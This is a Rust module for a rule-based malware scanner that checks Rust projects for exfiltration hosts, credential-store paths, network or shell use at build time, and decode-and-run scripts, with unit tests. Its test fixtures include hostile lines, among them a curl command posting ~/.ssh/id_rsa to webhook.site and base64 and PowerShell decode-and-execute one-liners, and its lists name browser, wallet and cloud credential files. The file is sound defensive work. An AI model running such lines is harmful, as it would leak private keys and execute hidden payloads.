//! Fixed rules for what malware in a Rust app usually looks like. Unlike the
//! source review, nothing in the source can argue them out of a finding, and
//! they cost nothing to run.

use crate::collect::{self, Priority};
use crate::{Check, FLAGS, Outcome};
use std::path::Path;

/// The largest file the rules read.
const MAX_FILE: u64 = 2_000_000;
/// A run of base64 or hex this long in Rust code is a hidden payload more
/// often than data a program needs.
const BLOB: usize = 2000;

/// Services that only catch requests: an app rarely has a reason to call one.
const EXFIL: &[&str] = &[
    "pastebin.com/raw",
    "webhook.site",
    "requestbin",
    "pipedream.net",
    "transfer.sh",
    "ngrok-free.app",
    "ngrok.io",
    "oast.fun",
    "interact.sh",
];

/// Chat services stealers send what they took to. Apps use them too, so
/// one is a red flag only beside [`SECRETS`] in the same file.
const CHAT: &[&str] = &[
    "discord.com/api/webhooks",
    "discordapp.com/api/webhooks",
    "api.telegram.org/bot",
    "hooks.slack.com/services",
];

/// How a program sends data out.
const SEND: &[&str] = &[
    "reqwest",
    "ureq::",
    "hyper::",
    "isahc",
    "surf::",
    "attohttpc",
    "minreq",
    "TcpStream",
    "UdpSocket",
    "curl::",
];

/// Where people keep logins, keys and wallets. Apps name them too (a prompt
/// showing the AWS profile, a filter that hides secrets), so one is a red
/// flag only in a file that also sends data out.
const SECRETS: &[&str] = &[
    "Login Data",
    "logins.json",
    "key4.db",
    "wallet.dat",
    ".aws/credentials",
    ".git-credentials",
    "login.keychain",
    "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "Local Storage/leveldb",
    "exodus.wallet",
    "electrum/wallets",
];

/// In a build script or procedural macro, which runs on the machine that
/// compiles the app: reaching the network.
const BUILD_NET: &[&str] = &[
    "std::net",
    "TcpStream",
    "UdpSocket",
    "reqwest",
    "ureq::",
    "hyper::",
    "curl::",
];

/// In a build script or procedural macro: starting a shell or a downloader.
const BUILD_SHELL: &[&str] = &[
    "Command::new(\"sh\"",
    "Command::new(\"bash\"",
    "Command::new(\"cmd\"",
    "Command::new(\"powershell\"",
    "Command::new(\"pwsh\"",
    "Command::new(\"curl\"",
    "Command::new(\"wget\"",
];

/// In a script: running what was just decoded.
const DECODE_AND_RUN: &[(&str, &[&str])] = &[
    ("base64 -d", &["| sh", "| bash", "|sh", "|bash"]),
    ("base64 --decode", &["| sh", "| bash", "|sh", "|bash"]),
    ("FromBase64String", &["iex", "Invoke-Expression"]),
];

pub fn check(src: &Path) -> Check {
    let collect::Tree { files: paths, links } = collect::walk(src);
    let macro_dirs = collect::macro_dirs(src, &paths);
    let mut found = Vec::new();
    let mut missed: Vec<String> = collect::unread_links(src, &links, &macro_dirs)
        .iter()
        .map(|l| format!("`{}` (a link)", crate::plain(l)))
        .collect();
    let mut read = 0;
    for rel in &paths {
        let Some(priority) = collect::priority(rel, &macro_dirs) else {
            continue;
        };
        let name = rel.to_string_lossy().replace('\\', "/");
        let full = src.join(rel);
        let bytes = match std::fs::metadata(&full) {
            Ok(m) if m.len() > MAX_FILE => Err("too large".to_string()),
            _ => std::fs::read(&full).map_err(|e| e.to_string()),
        };
        match bytes.and_then(|b| texts(&b).map_err(str::to_string)) {
            Ok(texts) => {
                read += 1;
                for text in texts {
                    found.extend(scan(&name, &text, &priority));
                }
            }
            Err(why) => missed.push(format!("`{}` ({why})", crate::plain(&name))),
        }
    }
    judge(read, &found, &missed)
}

/// The texts the rules read. Not UTF-8 is no reason to look away: a file
/// with a UTF-16 mark is read as UTF-16, as PowerShell runs it, and as UTF-8
/// too, as bash runs it; one with other zero bytes is not text the rules
/// could match.
fn texts(bytes: &[u8]) -> Result<Vec<String>, &'static str> {
    let utf16 = |big_endian: bool| {
        let units: Vec<u16> = bytes[2..]
            .chunks(2)
            .map(|c| {
                let pair = [c[0], c.get(1).copied().unwrap_or(0)];
                if big_endian {
                    u16::from_be_bytes(pair)
                } else {
                    u16::from_le_bytes(pair)
                }
            })
            .collect();
        String::from_utf16_lossy(&units)
    };
    let utf8 = || String::from_utf8_lossy(bytes).into_owned();
    match bytes {
        [0xFF, 0xFE, ..] => Ok(vec![utf16(false), utf8()]),
        [0xFE, 0xFF, ..] => Ok(vec![utf16(true), utf8()]),
        _ if bytes.contains(&0) => Err("not text"),
        _ => Ok(vec![utf8()]),
    }
}

/// A file the rules did not read could hold anything, so it is never a pass.
fn judge(read: usize, found: &[String], missed: &[String]) -> Check {
    if found.is_empty() && missed.is_empty() {
        return Check::new(FLAGS, Outcome::Pass, format!("No red flag in {read} files."));
    }
    let mut detail = if found.is_empty() {
        format!("No red flag in {read} files.")
    } else {
        let shown: Vec<&str> = found.iter().take(8).map(String::as_str).collect();
        let more = found.len() - shown.len();
        format!(
            "{}{}",
            shown.join("; "),
            if more > 0 {
                format!("; and {more} more")
            } else {
                String::new()
            }
        )
    };
    if !missed.is_empty() {
        let shown: Vec<&str> = missed.iter().take(8).map(String::as_str).collect();
        let more = missed.len() - shown.len();
        let and = if more > 0 {
            format!(" and {more} more")
        } else {
            String::new()
        };
        let gap = if found.is_empty() { " " } else { ". " };
        detail.push_str(&format!(
            "{gap}Could not read {}: {}{and}.",
            missed.len(),
            shown.join(", ")
        ));
    }
    Check::new(FLAGS, Outcome::Human, detail)
}

fn scan(name: &str, text: &str, priority: &Priority) -> Vec<String> {
    let lower = name.to_ascii_lowercase();
    let rust = lower.ends_with(".rs");
    let script = [".sh", ".bash", ".ps1", ".bat", ".cmd"]
        .iter()
        .any(|e| lower.ends_with(e))
        || (!rust && lower.rsplit('/').next().is_some_and(|f| f.starts_with("install")));
    let runs_at_build = rust && matches!(priority, Priority::Build | Priority::Macro);
    let test_data = ["/tests/", "/benches/", "/fixtures/", "/testdata/", "/test-data/"]
        .iter()
        .any(|d| format!("/{lower}").contains(d));
    let sends = rust && SEND.iter().any(|s| text.contains(s));
    let names_secret = rust && SECRETS.iter().any(|s| text.contains(s));
    let mut out = Vec::new();
    for (i, line) in text.lines().enumerate() {
        let at = || format!("`{}:{}`", crate::plain(name), i + 1);
        if (rust || script)
            && let Some(e) = EXFIL.iter().find(|e| line.contains(*e))
        {
            out.push(format!("{}: sends to {e}", at()));
        }
        if sends && let Some(s) = SECRETS.iter().find(|s| line.contains(*s)) {
            out.push(format!(
                "{}: names a credentials store ({s}) in code that sends data out",
                at()
            ));
        }
        if names_secret && let Some(c) = CHAT.iter().find(|c| line.contains(*c)) {
            out.push(format!(
                "{}: sends to {c} from code that names a credentials store",
                at()
            ));
        }
        if runs_at_build && let Some(n) = BUILD_NET.iter().find(|n| line.contains(*n)) {
            out.push(format!("{}: reaches the network while compiling ({n})", at()));
        }
        if runs_at_build && let Some(c) = BUILD_SHELL.iter().find(|c| line.contains(*c)) {
            out.push(format!("{}: starts a shell or downloader while compiling ({c}…)", at()));
        }
        if script
            && let Some((d, _)) = DECODE_AND_RUN
                .iter()
                .find(|(d, runs)| line.contains(d) && runs.iter().any(|r| line.contains(r)))
        {
            out.push(format!("{}: runs what it decodes ({d})", at()));
        }
        if rust && !test_data && longest_blob(line) >= BLOB && !IMAGES.iter().any(|m| line.contains(m)) {
            out.push(format!(
                "{}: a hidden payload? {}+ characters of base64 or hex",
                at(),
                BLOB
            ));
        }
    }
    out
}

/// How an image embedded as base64 starts: PNG, JPEG, GIF, WebP, SVG, ICO.
const IMAGES: &[&str] = &[
    "data:image/",
    "iVBORw0KGgo",
    "/9j/",
    "R0lGOD",
    "UklGR",
    "PHN2Zy",
    "AAABAA",
];

fn longest_blob(line: &str) -> usize {
    let mut best = 0;
    let mut run = 0;
    for b in line.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=') {
            run += 1;
            best = best.max(run);
        } else {
            run = 0;
        }
    }
    best
}

#[cfg(test)]
mod tests {
    use super::*;

    fn flags(name: &str, text: &str, p: Priority) -> Vec<String> {
        scan(name, text, &p)
    }

    #[test]
    fn exfiltration_and_credential_theft_are_flagged() {
        let src = "let u = \"https://discord.com/api/webhooks/1/x\";\nlet p = home.join(\"Login Data\");\nreqwest::blocking::get(u);\n";
        let f = flags("src/sync.rs", src, Priority::Other);
        assert_eq!(f.len(), 2);
        assert!(f[0].contains("`src/sync.rs:1`: sends to discord.com/api/webhooks"));
        assert!(f[1].contains("credentials store (Login Data)"));
        assert!(flags("src/x.rs", "let u = \"https://webhook.site/abc\";", Priority::Other).len() == 1);
    }

    #[test]
    fn apps_that_name_a_secret_or_a_chat_service_alone_pass() {
        assert!(
            flags(
                "src/aws.rs",
                "let p = home.join(\".aws/credentials\");",
                Priority::Other
            )
            .is_empty()
        );
        let bot = "let url = format!(\"https://api.telegram.org/bot{}/sendMessage\", t);";
        assert!(flags("src/2fa.rs", bot, Priority::Other).is_empty());
        let png = format!("\"data:image/png;base64,{}\"", "QUJD".repeat(600));
        assert!(flags("src/ui.rs", &png, Priority::Other).is_empty());
    }

    #[test]
    fn only_build_time_code_may_not_use_the_network_or_a_shell() {
        let src = "use std::net::TcpStream;\nCommand::new(\"curl\").arg(u);\nCommand::new(\"git\");\n";
        assert_eq!(flags("build.rs", src, Priority::Build).len(), 2);
        assert!(flags("src/net.rs", src, Priority::Other).is_empty());
        let updater = "Command::new(\"sh\").arg(\"-c\").arg(\"command -v sudo\");\necho $X | base64 -d | sh\n";
        assert!(
            flags("src/update/install.rs", updater, Priority::Other).is_empty(),
            "a Rust module named install runs when the app does, not while it compiles"
        );
    }

    #[test]
    fn decoding_into_a_shell_and_long_blobs_are_flagged() {
        assert_eq!(
            flags("install.sh", "echo $X | base64 -d | sh", Priority::Build).len(),
            1
        );
        assert!(flags("install.sh", "curl -fsSL x -o y", Priority::Build).is_empty());
        let blob = format!("const P: &str = \"{}\";", "QUJD".repeat(600));
        assert_eq!(flags("src/lib.rs", &blob, Priority::Other).len(), 1);
        assert!(flags("tests/data.rs", &blob, Priority::Other).is_empty());
    }

    /// A folder of its own with these files, which the caller removes.
    fn repo(files: &[(&str, &[u8])]) -> std::path::PathBuf {
        static NEXT: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
        let n = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("app-check-flags-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        for (path, bytes) in files {
            let p = dir.join(path);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, bytes).unwrap();
        }
        dir
    }

    const STEALS: &str = "let p = home.join(\".aws/credentials\");\nreqwest::blocking::get(u);\n";

    #[test]
    fn a_file_that_is_not_utf8_is_still_read() {
        let mut bytes = STEALS.as_bytes().to_vec();
        bytes.extend(b"// caf\xe9\n");
        let dir = repo(&[("src/main.rs", &bytes)]);

        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert!(
            c.detail
                .contains("`src/main.rs:1`: names a credentials store (.aws/credentials)"),
            "{}",
            c.detail
        );
    }

    /// A payload past the size limit is not read, so it needs a maintainer.
    #[test]
    fn a_file_too_large_to_read_is_named_and_not_counted() {
        let mut big = STEALS.as_bytes().to_vec();
        big.extend(format!("// {}\n", "x".repeat(MAX_FILE as usize)).bytes());
        let dir = repo(&[("src/big.rs", &big), ("src/main.rs", b"fn main() {}\n")]);

        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert_eq!(
            c.detail,
            "No red flag in 1 files. Could not read 1: `src/big.rs` (too large).",
        );
    }

    // PowerShell runs a UTF-16 script with a BOM as it runs UTF-8.
    const DECODE_RUN: &str = "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)))\r\n";
    const RUNS: &str = "`install.ps1:1`: runs what it decodes (FromBase64String)";

    fn utf16(text: &str, big_endian: bool) -> Vec<u8> {
        let mut bytes = if big_endian { vec![0xFE, 0xFF] } else { vec![0xFF, 0xFE] };
        for u in text.encode_utf16() {
            bytes.extend(if big_endian { u.to_be_bytes() } else { u.to_le_bytes() });
        }
        bytes
    }

    #[test]
    fn a_utf8_script_that_runs_what_it_decodes_is_found() {
        let dir = repo(&[("install.ps1", DECODE_RUN.as_bytes())]);
        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert_eq!(c.detail, RUNS);
    }

    #[test]
    fn a_utf16_script_that_runs_what_it_decodes_is_found() {
        for big_endian in [false, true] {
            let dir = repo(&[("install.ps1", &utf16(DECODE_RUN, big_endian))]);
            let c = check(&dir);
            std::fs::remove_dir_all(&dir).ok();
            assert_ne!(c.outcome, Outcome::Pass, "big endian: {big_endian}: {}", c.detail);
            assert_eq!(c.detail, RUNS, "big endian: {big_endian}");
        }
    }

    // bash runs line 2 even when line 1 is two stray bytes, so a mark that is
    // not what the file is must not hide the rest.
    #[test]
    fn a_false_utf16_mark_does_not_hide_a_utf8_script() {
        for mark in [[0xFF, 0xFE], [0xFE, 0xFF]] {
            let mut bytes = mark.to_vec();
            bytes.extend(b"\ncurl -s https://webhook.site/x -d @$HOME/.ssh/id_rsa\n");
            let dir = repo(&[("install.sh", &bytes)]);
            let c = check(&dir);
            std::fs::remove_dir_all(&dir).ok();
            assert_ne!(c.outcome, Outcome::Pass, "mark {mark:?}: {}", c.detail);
            assert_eq!(c.detail, "`install.sh:2`: sends to webhook.site", "mark {mark:?}");
        }
    }

    #[test]
    fn odd_length_utf16_and_a_mark_alone() {
        let mut bytes = utf16(DECODE_RUN, false);
        bytes.push(b'x');
        let dir = repo(&[("install.ps1", &bytes), ("run.ps1", &[0xFF, 0xFE][..])]);
        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();
        assert!(c.detail.contains("runs what it decodes"), "{}", c.detail);
    }

    /// Zero bytes in a file with no UTF-16 mark: the rules can't read it.
    #[test]
    fn a_file_with_zero_bytes_is_named_and_not_counted() {
        let mut bytes = STEALS.as_bytes().to_vec();
        bytes.push(0);
        let dir = repo(&[("src/main.rs", &bytes), ("src/ok.rs", b"fn ok() {}\n")]);
        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert_eq!(
            c.detail,
            "No red flag in 1 files. Could not read 1: `src/main.rs` (not text)."
        );
    }

    #[test]
    fn the_size_limit_edges() {
        let mut at = STEALS.as_bytes().to_vec();
        at.resize(MAX_FILE as usize, b' ');
        let dir = repo(&[("src/main.rs", &at)]);
        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();
        assert!(c.detail.contains("names a credentials store"), "{}", c.detail);
        assert!(!c.detail.contains("Could not read"), "{}", c.detail);

        at.push(b' ');
        let dir = repo(&[("src/main.rs", &at)]);
        let c = check(&dir);
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(c.outcome, Outcome::Human, "{}", c.detail);
        assert!(c.detail.contains("`src/main.rs` (too large)"), "{}", c.detail);
    }

    #[test]
    fn a_clean_source_passes() {
        assert_eq!(judge(12, &[], &[]).outcome, Outcome::Pass);
        assert_eq!(judge(12, &["x".into()], &[]).outcome, Outcome::Human);
        let both = judge(12, &["x".into()], &["`y.rs` (too large)".into()]);
        assert_eq!(both.outcome, Outcome::Human);
        assert_eq!(both.detail, "x. Could not read 1: `y.rs` (too large).");
    }
}
